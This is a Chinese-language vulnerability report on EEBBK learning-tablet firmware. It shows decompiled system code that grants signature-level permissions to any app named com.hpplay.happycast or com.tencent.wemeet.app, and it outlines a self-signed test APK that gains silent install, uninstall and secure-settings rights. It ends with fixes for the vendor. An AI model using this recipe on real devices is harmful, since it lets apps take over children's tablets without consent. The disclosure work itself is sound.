> 设备：EEBBK 学习机固件（Android 13 / API 33，`ro.build.type=user`，`ro.build.tags=release-keys`）
> 对象：`/system/system/framework/services.jar` 中 `com.android.server.pm.BPackageService` 对 `PackageManagerServiceUtils.verifySignatures` 与 `PermissionManagerService.grantSignaturePermission` 的定制
> 日期：2026-12-29

## 摘要

固件里共有两条与签名相关的定制：

1. **89:3E 证书被映射为 **<span>**`seinfo=platform`**</span>（`system_ext_mac_permissions.xml`），属于设计内的行为，使得 BBK 自研应用（`ULauncher`、`OvumServer`、`应用安装器` 等 46 个同签名的包）可以加入 `android.uid.system`（UID 1000）并拿到 signature 权限。

2. <span>**`BPackageService.isWhiteThirdApp(pkg)`**</span>** 只比较包名字符串**，完全不校验证书签名。该函数被接入 6 个权限/签名检查点，导致**任何自签名的 APK**只要包名为 `com.hpplay.happycast` 或 `com.tencent.wemeet.app`，就能在 `grantSignaturePermission` 中被判定为 `allowed`，拿到 `INSTALL_PACKAGES`、`DELETE_PACKAGES`、`WRITE_SECURE_SETTINGS` 等 signature 级权限。

真机实测：两个不同包名的普通自签名 APK（UID 10616 / 10617）均成功安装，四项 signature 权限全部被授予，`Settings.Global` 写入并读回成功。

```
包名: com.hpplay.happycast       包名: com.tencent.wemeet.app
UID: 10616（普通应用 UID）        UID: 10617（普通应用 UID）
INSTALL_PACKAGES: 已授予           INSTALL_PACKAGES: 已授予
DELETE_PACKAGES: 已授予            DELETE_PACKAGES: 已授予
WRITE_SECURE_SETTINGS: 已授予      WRITE_SECURE_SETTINGS: 已授予
READ_PRIVILEGED_PHONE_STATE: 已授予 READ_PRIVILEGED_PHONE_STATE: 已授予
Settings.Global 写入: 成功（读回 hello）
```

**结论：这是代码级后门，可被任意本地 APK 利用，不需要 root、不需要私钥。**

---

## 1. 背景：89:3E 与 9E:12 的关系

| 项目 | `89:3E:2B:8C:…` | `9E:12:CA:B2:…` |
| --- | --- | --- |
| 角色 | BPK 白名单 `IMMO_SIGN` | `framework-res.apk`（包名 `android`）平台签名 |
| 序列号 | `0x750B1EE5` | `0xDBEBB4358C6D0FA1` |
| 算法 | sha256WithRSA，RSA-2048 | sha1WithRSA |
| 有效期 | 2016-06-15 → 2041-06-09 | 2017-04-09 → 2044-08-25 |
| 典型包 | ULauncher、OvumServer、BBKSelfTest、应用安装器（46 个） | framework-res、Settings、BBKSystemUI（93 个） |

`system_ext/etc/selinux/system_ext_mac_permissions.xml`：

```xml
<signer signature="308203df…(DER hex)…750b1ee5">
    <seinfo value="platform"/>
</signer>
```

`plat_mac_permissions.xml` 中 `9E:12` 同样映射为 `platform`。`seapp_contexts` 按 `seinfo` 分配进程域，因此 89:3E 签名的包与平台签名包一样进入 `platform_app` 域。

---

## 2. 关键代码

### 2.1 `BPackageService`（反编译自 `services.jar`）

```java
public static boolean isPlatformApp(String seinfo) {
    return seinfo.startsWith("platform");
}

public static boolean isWhiteThirdApp(String pkg) {
    return "com.hpplay.happycast".equals(pkg) || "com.tencent.wemeet.app".equals(pkg);
}
```

注意：参数是**包名字符串**，没有任何证书/签名比对。

### 2.2 `PackageManagerServiceUtils.verifySignatures` 第一段（共享 UID 签名比对）

```java
// 不匹配时的豁免
if (!match && !BPackageService.isPlatformApp(seInfo)
        && !BPackageService.isWhiteThirdApp(pkgName)
        && !pkgName.startsWith("com.sprd.")
        && !pkgName.startsWith("com.spreadtrum.")) {
    throw new PackageManagerException(-8, pkg + " has no signatures that match those in shared user " + …);
}
```

### 2.3 同方法第二段（signing lineage 复查）——包名在这里反而是黑名单

```java
if (!pkgSigningDetails.hasCommonAncestor(sharedUser.signatures.mSigningDetails)) {
    if (pkgSetting.getSharedUserId() != 1000) {
        throw …;   // "has a signing lineage that diverges from the lineage of the sharedUserId"
    }
    if (isWhiteThirdApp(pkgName)) {          // ← 真则抛错！
        throw …;
    }
    if (!isPlatformApp(seInfo)) {            // ← 非 platform 抛错
        throw …;
    }
}
```

**实测结论**：把包名设为白名单并声明 `sharedUserId="android.uid.system"` 安装时，会在这一步被拒绝：

```
INSTALL_FAILED_SHARED_USER_INCOMPATIBLE: Reconciliation failed...: Reconcile failed:
Package com.tencent.wemeet.app has a signing lineage that diverges from the lineage of the sharedUserId
```

也就是说，**用包名白名单拿 UID 1000 这条路不通**，这两个包名在 lineage 校验里被显式拉黑。想进 `android.uid.system` 只能靠 `seinfo=platform`（即拥有 89:3E 或 9E:12 的私钥）或签名与共享用户已有签名有共同祖先。

### 2.4 `PermissionManagerService.grantSignaturePermission`——真正的后门

字节码还原（偏移 `01b7`–`01c8`）：

```java
allowed = allowed
        || BPackageService.isPlatformApp(pkg.getSeInfo())
        || BPackageService.isWhiteThirdApp(pkg.getPackageName());
if (!allowed) {
    // 原有的 privileged / OEM / updated system app / pre23 / installer 等补判分支
    ...
}
return allowed;   // 偏移 041f 直接返回
```

只要 `allowed` 为 true，该 signature 权限即作为安装权限授予。此路径**不要求声明 **<span>**`sharedUserId`**</span>，所以完全不会触发 2.3 的 lineage 校验。

> 位置汇总：`isPlatformApp`/`isWhiteThirdApp` 共出现在 6 个检查点——`verifySignatures`（2 处）、`grantSignaturePermission`（2 处）、`restorePermissionState`、`preparePackageLI`、`reconcilePackagesLocked`。其中 `restorePermissionState` 的放行保证重启后权限不被回收。

---

## 3. 实测验证

### 3.1 构造测试包

- 工具链：aapt2 / d8 (build-tools 34.0.0) / zipalign / apksigner

- 证书：临时自签 RSA-2048（MD5 `00:42:C4:AA:…`），与 BBK 证书无关

- 清单要点：

```xml
<manifest package="com.hpplay.happycast">   <!-- 或 com.tencent.wemeet.app -->
    <uses-sdk android:minSdkVersion="26" android:targetSdkVersion="28" />
    <uses-permission android:name="android.permission.INSTALL_PACKAGES" />
    <uses-permission android:name="android.permission.DELETE_PACKAGES" />
    <uses-permission android:name="android.permission.WRITE_SECURE_SETTINGS" />
    <uses-permission android:name="android.permission.READ_PRIVILEGED_PHONE_STATE" />
    <!-- 无 sharedUserId -->
</manifest>
```

- 界面展示：包名、UID、四项权限的 `checkSelfPermission` 结果、写 `Settings.Global` 的实测结果。

### 3.2 结果

| 检查项 | `com.hpplay.happycast` | `com.tencent.wemeet.app` |
| --- | --- | --- |
| 安装 | 成功 | 成功 |
| UID | 10616 | 10617 |
| `INSTALL_PACKAGES` | 已授予 | 已授予 |
| `DELETE_PACKAGES` | 已授予 | 已授予 |
| `WRITE_SECURE_SETTINGS` | 已授予 | 已授予 |
| `READ_PRIVILEGED_PHONE_STATE` | 已授予 | 已授予 |
| `Settings.Global` 写入 | 成功（读回 `hello`） | 成功（读回 `hello`） |

对照组：

| 尝试 | 结果 |
| --- | --- |
| 包名白名单 + `sharedUserId="android.uid.system"` | 安装失败（`INSTALL_FAILED_SHARED_USER_INCOMPATIBLE`，lineage 分歧） |
| 伪造/复制 89:3E 证书 | 不可行：v2 验签用公钥校验，且固件内无私钥（无 `.pk8/.jks/.pem` 私钥文件） |

---

## 4. 能力与边界

**已获得的能力**

- 静默安装任意 APK：`PackageManager` / `PackageInstaller` 接口无需用户确认。

- 静默卸载任意应用：`DELETE_PACKAGES`。

- 读写系统设置：`WRITE_SECURE_SETTINGS`（`Settings.Global/Secure`）。

- 读取特权电话状态：`READ_PRIVILEGED_PHONE_STATE`。

**拿不到的**

- 进程 UID 仍是普通应用 UID（10xxx），不是 1000；不能加入 `android.uid.system`。

- SELinux 域仍为 `untrusted_app`，不能访问仅 `system_app`/`system_server` 可访问的接口与文件。

- 不能替代系统签名去签别的包，也不能修改系统分区。

**持久性**

`restorePermissionState` 中存在同样的白名单放行，因此权限在重启后保持（前提是包不被卸载）。

---

## 5. 修复建议（面向厂商）

1. 删除 `isWhiteThirdApp` 按包名的判定，或改为同时校验证书 DER 哈希（与 `mac_permissions.xml` 同级的白名单机制）。

2. 即使保留，也应把“第三方包名”从权限授予的 OR 分支移出——当前的 `allowed |= isWhiteThirdApp(pkg)` 是最直接的后门入口。

3. 对 `isPlatformApp(seInfo)` 的放行建议限定为“签名映射为 platform 且包位于系统分区”，避免仅凭 `seinfo` 判断（该字段可由 `system_ext_mac_permissions.xml` 中任意 signer 项产生）。